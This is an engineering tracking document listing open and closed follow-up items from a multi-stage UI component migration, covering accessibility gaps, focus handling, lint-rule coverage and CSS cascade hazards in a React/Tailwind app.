# S3 follow-ups

These are left over from building S3 (`2026-11-25-project-ax-ui-s3-states-feedback.md`). Each is either a ruling that was parked or a finding deferred as minor. None of them loses functionality badly enough to block S3.

The user's directive for this migration applies: **the functionality must stay the same, not the look.** The goal is maximum reuse of components. So visual-only differences are not listed here.

## Should become cards

- **Retry drops focus (partly closed in S4).** `WorkspaceAttachmentChip`'s "Try again" now keeps focus. The package-level `AsyncState` retry is still open. Pressing "Try again" switches `AsyncState` from error to loading, so the button unmounts and keyboard focus falls to `<body>`. Fix it once in `packages/ui`, for example by focusing the status container on retry.
- **CLOSED in S4: GeneratedFileChip stays on its own markup until S4 `FileTile`.** It now uses `FileTile`, and a busy chip keeps focus. Original note: Moving it onto the one-line ui `Button` (fixed 40px height, no wrap) made long names overflow the chip and cover the next one, checked on kind; the change was reverted in #1262. Its shadcn button still sets `disabled` while busy, which drops focus.
- **CLOSED in S6a-1: IconAction busy sites need a disabled-reason tooltip.** `IconButton` takes `disabledReason` now. Original note: The sites are TaskPage 907/971/992/1019 and TaskReplyBox 316. The package `IconButton` shows no tooltip while disabled. Do this in S6a.
- **CLOSED in S6b-1:** **Delete task dialog.** It stays a `Dialog` because it offers "Pause instead". Moving it to `ConfirmAction` would drop that choice, which needs product sign-off; revisit in S6b. Pause agents also stays a `Dialog`, because it has a Reason field. TaskDeleteDialog is a `ConfirmAction` with "Pause instead" in its body, so the choice stayed; Pause agents is a `FormDialog`.
- **Conversation welcome needs a hero treatment.** Either a title role or an `EmptyState` size variant. S5b-2b, which frames the empty chat page, or S8. S7 and S7b don't take it.
- **Dialog scrim token.** `ConfirmAction` uses `canvas/80` for the scrim, which is faint in light mode. Add a dedicated `scrim` token.
- **Screenshot threshold.** Playwright's default per-pixel threshold of 0.2 let a fill change from white to 94% grey pass as no diff. Tighten it and confirm Docker runs stay stable.
- **`components/ui/alert.tsx` is dead and can't be imported.** A `.claude/memory` shard cites its path. A human hygiene commit with a `Memory-Rewrite:` trailer can fix the citation and delete the file.

## Small, file-level

- **Unannounced states:**
  - `LegacyConnectorEditDialog` no longer announces a finished OAuth host discovery. Keep one persistent status that holds the result text.
  - FactsMemory search: a no-match result isn't announced.
- **`readFailureCopy` callers with no `onRetry`.** In `ConnectorDetails` and `ConnectorsTab` (workspace), a failed read shows neither a retry nor a hint.
- **RoutinesList read-failure banner.** It says "Refresh" where the guide says "Try again". It was kept because the banner also carries write errors. Also, the busy "Refresh" while a fire is protected is reachable but has no test.
- **`focusAfterRemoval` relies on Radix's restore timing.** Consider a package-level focus-landing option on `Notice`. About six focusable notice frames re-implement this today with inconsistent rings.
- **Duplicate announcements:**
  - MarkDone confirmation: polite status plus focus means it is spoken twice.
  - Every agent switch announces "Loading agent".
  - VisualFrame announces "Loading visual" twice.
- **`AsyncState` API.** It requires `skeleton` and `loadingLabel` even when it only shows an error; a discriminated union would fix this. The convention test is case-sensitive on `label`.
- **ConfirmAction edge cases:**
  - **CLOSED in S6b-1:** a parent closes it mid-request, then the request rejects, so the error is stale on reopen (a settle from an earlier opening is ignored).
  - **CLOSED in S6b-1:** a throwing `errorMessage` becomes an unhandled rejection (a throwing `errorMessage` shows the default copy).
  - `iconOnly` without an `icon` falls back silently.
- **Toast:**
  - `duration: 0` used to mean sticky and now dismisses immediately (no caller uses it);
  - `dismissAll` is public but only used by tests;
  - danger toasts are polite, by ruling.
- **Ratchet:**
  - A widening may raise totals for unrelated violations; the backstop is CODEOWNERS plus branch protection.
  - A second config block that matches channel-web goes unseen.
- **Lint coverage.** Channel-web `.ts` files aren't covered by the tsx-only `ax-ui` block.
- **CLOSED in S6a-2: Busy label swaps.** The buttons keep their label and show a spinner (`busy`). Original note: About 35 shadcn buttons still swap their label while busy ("Saving…"). Migrate them in S6a.

## S4 follow-ups

Gaps in `ListRow` and friends that S4 found but did not fill. None loses functionality; each has a workaround in place.

- ~~**`ListRow` has no current-item state.**~~ Closed in S5a-2: `SidebarChats` rows are `NavItem current`.
- **`ListRow` can't hold a group heading.** `TodayTaskGroup` is an `h2` plus a named group inside the queue `List`, so it stays a raw `<li>`. Either a `ListGroup` or a heading slot would let both go.
- **`expandable` is not controllable.** `RoutinesList` and `DecisionRow` need the parent to open or close a row, so they own their own toggles.
- **No `aria-controls` on the `RoutinesList` runs toggle.** The button says it is expanded but does not point at what it expands.
- **`HeadingLevelContext` is not public.** Three raw `h1`/`h3` in channel-web wait on it.
- **`Timeline` has no non-entry item slot.** `TaskUpdates`' fold needs a raw `<li>`.
- ~~**`BundleFileView`'s selectable file list**~~ Closed in S5a-2: it had no caller, so it was deleted with its test.
- **Frozen raw `ul`/`li`/`dl`/`time` outside chat.** Widening `no-raw-elements` froze them in admin, settings and workspace files that S5/S6 will migrate, plus chat and markdown (S7). The ratchet only lets those counts fall. Markdown's are gone since S7-1 (the package `Markdown`); since S7-4 chat's sit only in Activity and the consent blocks (S7b).
- **CLOSED in S6a-2: `PeoplePicker` is the package `Combobox`.** Original note: **`PeoplePicker` stays a shadcn `Command` popup.** It arrived from main (agent sharing, #1266) during the S4 rebase. It is a search combobox with a listbox of options, not rows, so `List`/`ListRow` is the wrong fit; it moves to the package `Combobox` in S6a. It has no raw elements, so nothing was frozen for it. Its neighbours from the same PR, the owner rows in `AgentOwners` and the chosen-people rows in `AudienceDialog`, were rows and now use `List`/`ListRow`.

From the S4 before/after walk on kind (report kept locally; it holds dev data). Three regressions it found were fixed in the S4 PRs: a clock a week old dropping its time of day, the rail's Today name not starting with its visible text, and routine runs showing the raw trigger value. These are left:

- **An expandable row shows no expand cue.** The Today decision row lost its chevron when it became a `ListRow`; Enter and Space still toggle it, and neither the old nor the new row sets `aria-expanded`. An `expandable` row should draw the chevron and set `aria-expanded` itself.
- **`FileTile` in `chip`/`card` form has no download glyph.** The user-turn CSV chip and the generated-file chip lost their trailing download icon; the whole tile is the `Download <file>` button. A trailing action icon on `FileTile` would bring the cue back.
- **Sentences lost "on … at".** A moment a week or more away reads "You marked it done Sun, Oct 25, 2026, 11:23 AM" (was "on Sun, Oct 25 at 11:23 AM"). Same information; `momentWords` could take a sentence form.

## S2b follow-ups

- **CLOSED in S2b-2:** it migrated 88 elements in 30 files, counted after S6a merged (S6a's fields had already absorbed most wrappers and hints). Original note: S2b-2 migrates the rest after S6a merges (plan `2026-12-03-project-ax-ui-s2b-text-layout.md`, Tasks 9–13): the 80 deferred elements, the 9 in S5a's files, and whatever S6a's fields leave of their wrappers and hints.
- **No text or layout component takes `role`, `aria-*`, `ref`, `tabIndex` or `data-*`.** 51 listed elements keep raw markup because of one: live regions, labelled groups, focus targets. Count what is left after S5b's `Section` and S6a's `Form`.
- **`Inline` has no `stretch` and can't shrink.** Rows with no `items-*` now centre (look only), and `min-w-0` ×7 has nowhere to go.
- **`h3`/`h4` with `text-sm font-medium` wait on a public heading level.** This is the same gap as the S4 item about `HeadingLevelContext`.
- **`components/ui/field.tsx:60,67` exempts `.sr-only` children of a `Field` from `[&>*]:w-full`.** A `Field` child that S2b-2 moves to `visuallyHidden` (`ax-sr-only`) loses that exemption: still clipped, but its box goes full width and fails the walk's 1×1 px check. Add `ax-sr-only` to the exemption, or let S6a's `TextField` own the hidden label. S2b-1 has no such child. **Still open after S2b-2:** `field.tsx` still has the `.sr-only` exemption (`:60`, `:67`). S2b-2 moved no `Field` child to `visuallyHidden`, because the census skipped none for that reason. This stands for whoever migrates the composers (S7).
- **CLOSED in S2b-3:** `RunWarning.test` renders it and pins the hidden "Warning: " prefix and the untrusted text (commit `3d18e5fec`). Original note: **`RunWarning`'s hidden "Warning: " prefix has no test of its own.** No test file renders `RunWarning`; the walk is what covers it.
- **Colour-only and font-only strings have no prop:** `text-muted-foreground` alone ×16, `font-mono` ×10, `font-sans` ×7. Decide between a muted tone that keeps the surrounding size and picking a role per site. **S2b-3:** `font-mono` spans map to `Text role="code" inline`; 6 moved. What stays is the `font-mono break-all` span (no break-anywhere behaviour on `Text`) and font-mono on non-span elements.
- **Walk (S2b-1, 2026-12-03): no findings.** 82 surfaces × light/dark × 1440/390 on kind: aria snapshots, hidden words, axe and 390px scroll all unchanged (one relative timestamp ticked a minute between captures). Look changes are the §5.1 type collapse, gap rounding and `Inline` centring only.
- **Newcomers above the census cutoff, not migrated in S2b-2:** `leading-relaxed mt-2 text-[11.5px] text-muted-foreground` ×5, `flex flex-col gap-2 list-decimal pl-5 text-sm` ×5, `list-disc pl-5` ×5, `text-sm` ×5 and `mb-4` ×5. A later pass can decide which have a prop. **S2b-3:** see the next bullet.
- **Newcomers: what S2b-3 did and what is left.** S2b-3 migrated 31 elements (Batch F 16, Batch G 15), and the "Add file" swap: `flex gap-3 items-center`, `flex flex-wrap gap-2 items-center`, `flex flex-wrap gap-2`, `flex justify-end`, `flex flex-col gap-2 items-start`, `flex gap-1 items-center`, `text-[11.5px] text-muted-foreground` and `font-mono` (spans), per the plan's Mapping table. Left, each needing an API decision first: `min-w-0` (needs an `Inline` shrink option); `list-disc` / `list-decimal` (no bullet-list component); margin-only strings such as `mb-4` / `mt-4` (spacing belongs to the parent `Stack`); `text-muted-foreground` alone ×16 and `font-sans` ×7 (no tone prop); `font-medium …` (no strong meta role).
- **CLOSED in S5b-1 (#1305):** S5b-1 migrated the site; `flex items-center gap-3` no longer appears in `AgentForm.tsx`. Original note: **`components/admin/AgentForm.tsx:553` is the one site S2b-3 left.** `flex items-center gap-3` becomes `Inline gap="md"`. Migrate it after S5b-1 merges, since S5b-1 is editing that file.
- **`TaskPage`'s claim view scrolls sideways at 390px (683 px), before and after S2b-3.** A visually hidden reply hint ("Reply to … about this task") is 652 px wide. Its hidden box should be 1×1 (the S2b-1 walk measured it at 248.91×1 at 1440). Pre-existing.
- **`LegacyConnectorEditDialog.tsx` (~`:404`): `<span className="font-mono break-all">` stays raw.** `Text role="code"` has no break-anywhere behaviour.
- **Walk (S2b-3, 2026-12-07): no behaviour findings.** 34 surfaces × light/dark × 1440/390 on kind, 0 lost; aria, hidden words, axe and 390 scroll identical on 32 surfaces; the other 2 differ only by the allowed changes (six `generic` → `code` nodes in LegacyConnectorEditDialog; the decorative + icon of 'Add file' now `aria-hidden`). Look differs on 5 surfaces (16 of 136 pairs): the caption type collapse, code styling and the wider 'Add file'. Role and name of 'Add file' are unchanged. No new 390px scroll (FormActions and ConfirmAction rows 390/390). Not shown on kind, so jsdom covers them: GrantRow "no conversation" line (`GrantRow.test.tsx`), LearnedInChat paused block (`AgentViewLearned.test.tsx`, `LearnedInChat.test.tsx`), "Saved." on limits and instructions (`AgentAdvancedLimits.test.tsx`, `AgentInstructions.test.tsx`), "New routine for …" with several agents (`routines-list.test.tsx`), claim row without edit permission (`TaskMarkDone.test.tsx`, `TaskPage.test.tsx`), and the `SettingsActions` fallback (`SettingsActions.test.tsx`, new in S2b-3).
- **CLOSED in S2b-3:** the census (`s2b3-measure.cjs`) counts per element, not by that grep, and S2b-3's proof found 9 of 9 spans inline. Original note: **The plan's span grep undercounts.** Task 6 Step 4 matches `<span className=…` first, so a span with an earlier attribute is missed. S2b-2 found 12 of 13; `TaskFinishDate.tsx:290` has `id` first. Count per span instead.
- **CLOSED in S2b-3:** package buttons never shrink (`ax-shrink-0` in `ButtonBase`'s `BASE`, `1331b6b68`), and "Add file" is a package `Button` (`7afd32206`). At 390px it was 52.67 px wide with its icon outside the button; it is now 108.89 px with the icon inside. Original note: **The skill form's "Add file" button shrinks at 390px, and its + icon spills out.** This predates S2b. The 13px meta hint under it now sits so the icon overlaps its last letter ("instructions"). Nothing is lost, but it is a polish card: the button must not shrink (e.g. `shrink-0`).
- **Walk (S2b-2, 2026-12-07): no behaviour findings; one look note (the Add file overlap, above).** 60 surfaces × light/dark × 1440/390 on kind: aria, hidden words, axe and 390px scroll unchanged, except the two allowed generic-to-paragraph lines in the skill form (`SkillForm.tsx:645`, `:649`). Not established on kind (the dev data or the read-only rule can't show them, so jsdom tests cover them): BrandingTab and ModelConfigTab saved notes, FactsMemory rows, ApprovalCard, TaskAppUpdates setup lines, RoutinesList row text, the legacy dialog's OAuth custom-client line, two SkillsAppStore lines, AddConnector's consent row, AgentFiles binary/empty/truncated states, AgentInstructions saved text, and TaskSteps empty and at-cap lines.

## S2c follow-ups

What the composites escape hatch leaves open.

- **The automated report of new composites and CustomSections (§5.5).** This PR lists them by hand. A CI job that posts them needs PR-comment write permission and must treat PR text as untrusted, so it is its own card, with `security-checklist`.
- **The preset still has Tailwind's structural default scales:** font weight, line height, opacity, z-index, border width, grid columns, fractions and filters such as `invert`. So a composite can re-decide weight or leading next to a text role. Decide whether composites get a narrower preset.
- **What `composites-only-preset` can't see.** Inside a composite it reports any class value it can't read (`unreadableClass`): a prop, an import, a `let`, a call other than `cn`/`clsx`/`cx`, `.join()`. So a class can't reach a composite through a prop or from another file, and `cva` stays banned. Same-file consts and maps, members of them (`T?.[k]` included) and `cn`/`clsx`/`cx` calls are read. Still unseen: a `className` inside a JSX spread (`<div {...rest} />`, `<div {...{ className: c }} />`). Reject spreads onto raw elements in composites, or check what they spread.
- **`src/composites/` holds only `.tsx` files and `composites.css`.** `composites-css.test.ts` fails on anything else. The `ax-ui` lint blocks are `.tsx`-only, so a `.ts` file there would escape all three rules, and `custom-section` would still accept a component imported from it. Its classes would apply, too: the legacy build and `ui.css` already carry them. Widening the lint blocks to `.ts` is the larger fix; do it with lint for `.ts` files across channel-web.
- **The hand-written `ax-*` classes in `src/index.css`** share the preset's prefix and are frozen under `composites-only-preset`. The shell part is done in S5a-1: `.ax-app-frame`, `.ax-app-panels`, `.ax-panel` and `.ax-settings-frame` are deleted. `.ax-md` was deleted in S7-1, `.ax-pearl` (the welcome orb) in S7-2 and the composer classes in S7-3; `.ax-brand`, the last, was deleted in S8-5.
- **CLOSED in S2b-1:** Both take `visuallyHidden` now, and the reading composite uses it. Original note: There is no visually hidden option on `Heading` or `Text`. The reading composite keeps a raw `h2` and `p` with `ax-sr-only` because of it.
- **CLOSED in S6a-1 (package `Tooltip` and `Menu` exist): The full shadcn ban in composites** will bite S7 if a chat composite still needs a primitive the package hasn't shipped (Tooltip, Menu). Either land S6a's first, or narrow the composites block deliberately, with the design owner.
- **`composites.css` re-emits classes `ui.css` already has, after it.** A guard test fails when a re-emitted class would override a later `ui.css` `@media` rule: `ax-grid-cols-1` beating `md:ax-grid-cols-3`, or `ax-animate-spin` beating `motion-reduce:ax-animate-none` in `Spinner` and `Skeleton`. It doesn't cover a re-emitted shorthand moving past a longhand that `ui.css` orders after it (`ax-p-md` past `ax-pt-none`). Remove the hazard structurally: one restricted build over the package's `dist` and `src/composites`, replacing the `ui.css` import, or a `composites.css` that leaves out the classes `ui.css` has.
- **`dark:` in a composite follows the OS, not the app's theme toggle.** The preset sets no `darkMode`, so `dark:` compiles to `prefers-color-scheme`, while `theme.css` switches on `[data-theme]`. Tokens already flip with the theme, so `dark:` is never needed. Reject a `dark:` variant in composites in `composites-only-preset`, or set `darkMode` in the preset.
- **Composites may import any channel-web module**, including un-migrated `@/components/**` UI, so a one-line wrapper around a legacy component gets the `CustomSection` seal. Restrict composite imports to `react`, `@project-ax/ui`, `lucide-react`, `@/lib/**` and `src/composites/**`, and widen the list deliberately when S7 needs more.
- **`custom-section` doesn't follow an alias.** `const CS = CustomSection` then `<CS>` is not checked. Named and namespace imports (`<UI.CustomSection>`) are.
- **`custom-section` reports on the tag's last character** to sort after attribute-level reports, so an `eslint-disable-next-line` above a multi-line tag misses. Report on the whole opening tag (directProps first, stable sort) (T2-a).
- **`custom-section` test gaps and wording:** add an inline `import { type Grid }` case (the `importKind === 'type'` path exists) (T2-b); `<A.B.C />` is reported as `A.C`, so use the full dotted path (T2-c).
- **`__tests__/tester.js` duplicates `rules.test.js`'s RuleTester wiring** in `eslint-plugin-ui`. Share one (T2-d).
- **`lib/composites.js` has no direct tests.** `isCompositesFile` and `importsFromComposites` are exercised only through three rule suites. Add unit tests (Windows separators, `@/composites` alone, relative paths without a directory).
- **`composites-only-preset` reports a bad class in a const once, at its initializer**, because it walks each binding once per file. A disable comment has to sit at the initializer, not the use. Say so in the rule's doc comment (T3-b).
- **CLOSED in S7-4:** **The assistant-ui runtime sweep in `no-fixtures.test.ts` walks only `COMPONENTS_DIR`.** Add `src/composites/` when S7 moves chat composites there (T7-a).

## S5a follow-ups

What the frame PR (S5a-1) leaves open. From its before/after walk on kind (report kept locally; it holds dev data): 30 checks, 27 same, 1 look-only, 1 changed-accepted and 1 changed-better, 0 lost. The two changes: the drawer focuses its own container on open, and picking Tasks in the drawer now returns focus to "Open navigation" (it used to fall to `<body>`).

- **`inert` behind a modal.** The nav drawer and `ConfirmAction` leave focusable controls under `aria-hidden` (Radix's `hideOthers`). Putting `inert` on the page behind them would satisfy axe's `aria-hidden-focus`, and stories could then show a real page behind them.
- **Left for S5b:** the admin pane's padding and 760px column, `AgentRail`'s `aside`, and `SharedArtifactPage`'s `main`/`header`.
- **The `header` raw-element ban** waits for S5b, with `PageHeader`.
- **Found by the walk, older than this branch:**
  - The Settings › Skills agent picker has no accessible name (axe critical).
  - The agent switcher's accessible name doesn't contain its visible label.
  - Escape in the drawer's chat search closes the whole drawer.
  - At 390px, Settings › Skills "Add to workspace" overflows the pane.
- **DECIDED in S5a-1: `NavTrigger` has no `md:ax-hidden`.** S2c's composites cascade guard flagged it, and it only covered one paint, so it was dropped. The trigger renders nothing unless the shell is compact, so nothing needs to hide it. No follow-up.

## S5a-2 follow-ups

What the rows PR leaves open. From its before/after walk on kind (report kept locally; it holds dev data): 35 checks, 29 same, 5 better, 1 changed by an earlier decision (the "Chats" label is a caption, not a heading), 0 lost. axe: 0 new, 1 fixed.

- **`NavItem` as a link (`href`).** Workspace destinations have URLs, but rows are buttons that set state. Real links would also open in a new tab on middle-click. That is a behaviour change, so it needs its own card.
- **CLOSED in S6a-1: `SidebarSectionLabel`** is deleted; `UserMenu` is a package `Menu`. Original note: it only labelled `UserMenu`'s version footer, and went with S6a's `Menu`.
- **`BrandMark`** (inline `style`, `ax-brand`) sits in the sidebar header. It wants to be a composite, or a package `Brand` alongside S5b's `FocusPage`. **Done in S8-5:** the name is the `BrandWordmark` composite, and `.ax-brand` is deleted.
- **`AgentSwitcher`, `UserMenu` and the chat search box** wait for S6a. Partly done in S6a-1: both menus are the package `Menu`. The chat search box is a `TextField` (`type="search"`) since S6a-2.
- **The agent settings section nav at 768-1023px** stacks above the section and pushes it down (~290px at 900px). S5b's `DetailPage` is the place to fix it.
- **`no-classname` has no `components` option.** The ratchet already reads one.
- **The four `scripts/check-*-layout.mjs` smoke scripts** all fail on main and on this branch, identically. They need channel-web's mock-mode dev server (`vite` with `AX_BACKEND_URL` unset); against a kind preview they land on sign-in. Their headers should say so.
  - `check-agent-connector-layout`: a real problem. At 320px the connector name and status squeeze to ~39px. Fix the row, or update the script if that is accepted.
  - `check-routines-layout`, `check-agent-memory-layout`, `check-workspace-composer-layout`: stale (the section is now "Housekeeping"; there is no `Agent details` button; there is no `.group/thread` class).
- **Focus lands on `<body>`** after saving a chat rename, after opening a folder in Files (and on the dialog container at 390px; the "Files" breadcrumb likewise).
- **Agent settings** still marks the agent's latest chat current in the sidebar on `/settings/*`.
- **Carried from S5a-1, still open:** the agent switcher's name mismatch, the unnamed dropdown on Settings > Skills, and Escape in the 390px drawer search closing the drawer.
- **`nav-convention.test.ts`'s class-pair regex** can match across two separate quoted strings (a closing quote or a JSX apostrophe opens a false span). It is latent and the false positive is loud. Its comment-strip regex, `(^|\s)\/\/.*$` (nav-convention.test.ts:39), also strips a `//` inside a string literal (a URL, say) and the rest of that line with it, so it could hide a same-line violation. Also latent, and contrived. Fix both together: extract string literals first, then test each.
- **`NavSection collapsible` inside a collapsed `Sidebar`** can't be reopened (the rail has no toggle). Nothing uses that today.

## S6a follow-ups

What the controls PR (S6a-1: `Menu`, `Tooltip`, `Tabs`, `DataTable`) leaves open.

- **`no-classname`'s missing `components` option is not needed.** Banning a shadcn module through `uiModules` already stops its components carrying a `className`. The option waits for S8's partly replaced `Button`.
- **The per-tool verdict toggles** (`ConnectorToolPermissions`) are still on shadcn `toggle-group`. They need a package control.
- **`Segmented` (S5b).** Partly done in S6a-2 (single-choice only): the single-choice switches in `TaskForm`, `RoutineEditor` and `LegacyConnectorEditDialog` are now `RadioGroup` with `appearance="segmented"`. Still on shadcn `toggle-group`: `WorkspaceHeader`'s view switch and `ConnectorDetails`.
- **`ChatPanelToggles`** is still on shadcn `toggle-group`.
- **`ActiveHoursDaySelector`** is still on shadcn `toggle-group` for its day buttons.
- **UsagePrices Remove has no confirm** (rule 5). It deletes a price on one click.
- **RoutinesTab's admin tab is bare** (rule 9, S5b).
- **The layout scripts have stale steps.** `scripts/check-agent-memory-layout.mjs` fails at the 390px `Agent details` rail step; `check-agent-skills-routines.mjs` and `check-routines-layout.mjs` fail at their routines halves ("My routines" tab, "Morning brief"). All fail the same way on origin/main. This is S5a's follow-up.
- **CLOSED in S6a-2: A `Combobox` (Popover) inside a Dialog** now shares `Menu`'s scroll lock (`packages/ui/src/internal/scroll-lock.tsx`), with a story test. Original note: it needs the same scroll-lock pattern `Menu` uses.
- **`Stack` and `Inline` have no shrink option.** Neither sets `min-width: 0`, so a truncating child inside them can't shrink. Add the option, then move `UserMenu`'s menu header (two raw `div`s with `className`) onto them. Those two lines passed lint only because the file's frozen `no-classname` budget fell from 9 to 7 in the same change.
- **A `Menu` `note` isn't announced.** It should be the menu content's description; a menu that has only a note tells a screen-reader user nothing.
- **`Menu` needs a pinned trailing group.** With many agents, the switcher's "New agent" (`AgentSwitcher`) scrolls out of view with the list.
- **No test audits `repeatsName`.** A `Tooltip` site sets it only when its trigger's accessible name already says the label. Wrong one way, the label is said twice; wrong the other way, it is never said. The per-site audit lives only in the S6a-1 build notes. Add a test that checks every site.
- **`Tabs` should warn in development when its value matches no tab.** Every panel is hidden then, silently. SkillsAppStore had to add its own fallback when its Review tab went away.
- **Two stories build Radix by hand:** `IconButton`'s `DisabledWithReason` and `Tooltip`'s `Open`. Render the real components instead.
- **CLOSED in S7-3:** **Three file inputs stay raw and frozen.** Branding's file picker, the Slack bot-changes file input and ChatComposer's hidden input. A package `FilePicker` would replace them.
- **CLOSED in S7-3:** **ChatComposer's input is named only by its placeholder** (S7). Its hidden file input is `aria-hidden` and `tabIndex=-1`, not labelled.
- **CLOSED in S7-3:** **TaskReplyBox's compact composer stays on shadcn `field` and `input-group`** (frozen, S7). That is why `field.tsx`, `label.tsx` and `@radix-ui/react-label` stay in channel-web.
- **Footers left for S6b.** `RoutineEditor`, `SiteAgentsDialog`, `SkillForm`, `RemoteMcp` and `CredentialSlotForm` still hand-build their footers; they are not an exact submit + Cancel. `AgentForm` and `AddProviderForm` are on `FormActions`. The `TaskSteps` step editor is the remaining hand-built Save/Cancel footer (a small secondary package `Button` and a shadcn ghost Cancel). S6b-1 moved `SiteAgentsDialog` and `CredentialSlotForm` (now `CredentialSlotDialog`) onto `FormDialog`; the rest wait for S6b-3.
- **Two secret-ish fields lack password-manager ignore attributes.** The setup `StepModel` Anthropic API key and the connector Environment textarea have no `autoComplete="off"`, `data-1p-ignore`, `data-lpignore` or `data-bwignore`. Pre-existing (walk row 23); real password-manager extensions weren't run.
- **Step options ⋯ shows a spinner while its change is out** (`TaskSteps`, `busy={sent}`), on top of the row's own `aria-busy`. Consider `aria-disabled` only.
- **`Select` has no test for a disabled real option as the current value.** (S6a-2 final review.)
- **`Combobox` has no dev guard for duplicate option values.** cmdk keys its options by value.
- **The preset's `system-*` colours have no guard.** `system-canvas`, `system-text`, `system-highlight` and `system-highlight-text` are meant only under `forced-colors:`. A test that fails on an unprefixed `ax-*-system-*` class in `packages/ui/src` would enforce it.
- **cmdk's `aria-activedescendant` on open.** Check that the highlighted option is announced when the `Combobox` opens.
- **`ModelConfigTab`'s raw ref for a catalog-but-disabled model.** Check where focus-the-first-invalid lands.
- **CLOSED in S6b-2:** **Focus falls to `<body>` after attaching a skill.** Picking a skill, or Cancel, lands on "Attach skill", or on the new row's Detach when nothing is left to attach; Detach lands on the next row.
- **`RoutinesList`'s On/Off word isn't a click target** for its switch.
- **`RemoteMcp`'s key header is announced twice** by a screen reader.
- **CLOSED in S6b-1:** **`BotTokenReplaceDialog`'s footer at 390px** is side by side now (walk row 37); decide how it stacks (S6b). Its footer is `FormActions` inside `FormDialog`.
- **A saved cron value vs ArrowDown on Windows and Linux.** A native select fires `change` on arrow keys there; the interval select wasn't walked on those platforms.
- **CLOSED in S6b-2:** **`SkillsAppStore`'s Delete has no busy-state test.** Pinned by `SkillsAppStore.test.tsx`.
- **CLOSED in S6b-2:** **`ConnectorsTab`'s `Switch` doesn't use `busy`** while its change is out. The abilities switches use `busy`, and so do the sign-in method, self-improvement, default routine and routine switches.
- **`RadioGroup`'s blank option-label guard runs only in the `list` appearance**, not `segmented`.

## S7 follow-ups

- **`Markdown`'s scroll box is a bare `div[tabindex=0]`** while it scrolls (code blocks and tables). axe accepts it, but a screen reader announces nothing on focus. Consider `role="region"` with a name ("Code", "Table") — S7-1 walk.
- **CLOSED in S7b-1 (review):** `useTabStopWhileScrolling` keeps a box a Tab stop while the box itself has focus and drops it when focus leaves, if the box no longer overflows by then (a window losing focus doesn't count). It covers Markdown's code blocks and tables and CodeBlock's bounded block, which sits on consent surfaces. Pinned by `code-block.test.tsx`, `markdown.test.tsx` and the browser test `components-codeblock--bounded-long keeps focus when it stops overflowing`. Was: **Focus falls to `<body>`** if a focused `Markdown` scroll box stops overflowing (window widened), because its `tabindex` is removed.
- **Two `Markdown` documents with footnotes repeat the `footnote-label` id** (fixed and unprefixed in mdast-util-to-hast), so `aria-describedby` on the second one's references resolves to the first. Same as before S7-1.
- **A blanked link (`href=""`) opens a new tab of the app**, because every markdown link but a footnote's is `target="_blank"`. Same as before S7-1. (Footnote links jump within the reply since S7-1.)
- **`size="sm"` was dropped from `Markdown` in S7-1** because its only caller, the plain activity note, had been unreachable since #1159. S7b's activity steps bring back a compact size if they render markdown. **Moot (S7b plan, 2026-12-09):** the activity steps render plain text, not markdown.
- **`--tw-ax-invert` and `--tw-ax-hue-rotate` inherit** (packages/ui preset `filterUtilities`) like any custom property, so an `ax-hue-rotate-180` element inside an `ax-invert` one would invert too. Only `Image` uses them today. Register them with `@property { inherits: false }`, or ship one combined utility.
- **A visual's pre-load skeleton is shorter than its frame**, so on a remount the card steps once, from the skeleton to the recalled frame height (S7-2 walk; look only, no flash). Frame could draw its box at the given height before the document exists.
- **"Loading visual" may be announced twice** while a visual loads: first by VisualFrame's `AsyncState`, then by Frame's loading overlay once the frame mounts.
- **Done in S7b-4: the note's Stop is busy.** **The read-only Slack thread note's Stop still renamed itself "Stopping" and disables;** move it onto the busy pattern Composer uses (name stays "Stop", `aria-busy`, a second press ignored, focus kept).
- **`TextField` and `TextArea` still use 15px text below md**, so focusing one on an iPhone zooms the page (iOS Safari zooms into any focused field under 16px; we keep `maximum-scale` off so people can still zoom). S7-3 gave `Composer` `ax-text-body-touch` (16px below md, body from md, through a theme variable). For the two fields it is one class swap each, but not a free one: their phone stories (`Long label`) and every phone-width settings form change look, so it wants its own screenshot update and a walk.
- **Chat leftovers for S7b and S8.** Still raw after S7-4: the status shimmer row and Activity (the step list) → **done in S7b-2**; the grants region and the composer announcers and notes → **done in S7b-4**; `.ax-brand` → **deleted in S8-5**; the welcome hero → see its own item above; `Chart` waits for a caller.
- **A jump to a turn while a reply streams is pulled back to the end** by the next chunk (the stick-to-bottom pin). Same before S7-4. Let a deliberate jump drop the stick.
- **The composer growing hides the newest lines** of a reader stuck to the end, until the next growth: `Thread` observes its content column, not the region. Same before S7-4. Observe the region too.
- **Very fast streaming can undo a small wheel-up** inside the 64px slack (Chrome). Same before S7-4.
- **The accessibility contract calls the thread region focusable "for keyboard scrolling"**, but with `tabIndex=-1` it is reached by click or by code only (same as before). Reword the contract row, or make it a Tab stop by design.
- **`scripts/check-agent-memory-layout.mjs` fails at 390px**: it waits for an "Agent details" button and Chats/Files/Activity tabs that #1125 replaced with the side-panel toggles. Its memory-manager half passes.
- **CLOSED in S7b-1:** the guard now also checks same-level rules (state variants included), expands shorthands and maps logical sides to both physical sides, pairing classes that share one package string literal (`+` chains joined). Blind spot: classes that reach one element from different literals or maps (`cx(GAP, PRE)`, `ROLE[role]`). Was: **`cascadeHazards` (composites-css.test) only checks ui.css rules inside `@media` and never pairs logical with physical properties**, so a composite re-emitting `.ax-px-sm`/`.ax-rounded-lg` after ui.css could override a non-media `.ax-pl-*`/`.ax-rounded-*` on the same element. Nothing does today; extend the check before S7b adds composites.
- **`TurnAnchor`'s `highlight:ax-ring-1` depends on index.css's legacy `@tailwind base` (S8 risk).** The composites build emits utilities only, so the ring's `box-shadow` reads `--tw-ring-inset`, `--tw-ring-offset-width` and `--tw-ring-offset-color` defaults that only the legacy base layer emits (Tailwind 3.4 emits them regardless of whether a ring class is in use). S8 replaces that layer: give the preset its own ring utility with `var()` fallbacks, as `filterUtilities` does for invert, or the highlight's edge vanishes silently (the fill stays). S7b composites draw focus with the package outline classes, so they add no new dependency on the legacy base.

## S7b-1 follow-ups

- **The request block doesn't say when its input box scrolls;** the task block does (`DECISION_TASK_SCROLL_NOTE`). S7b-3 decides whether `CodeBlock` grows the same note. **S7b-3: not yet.** The note would add words to the request block, which is a change in function. It waits for a card of its own.
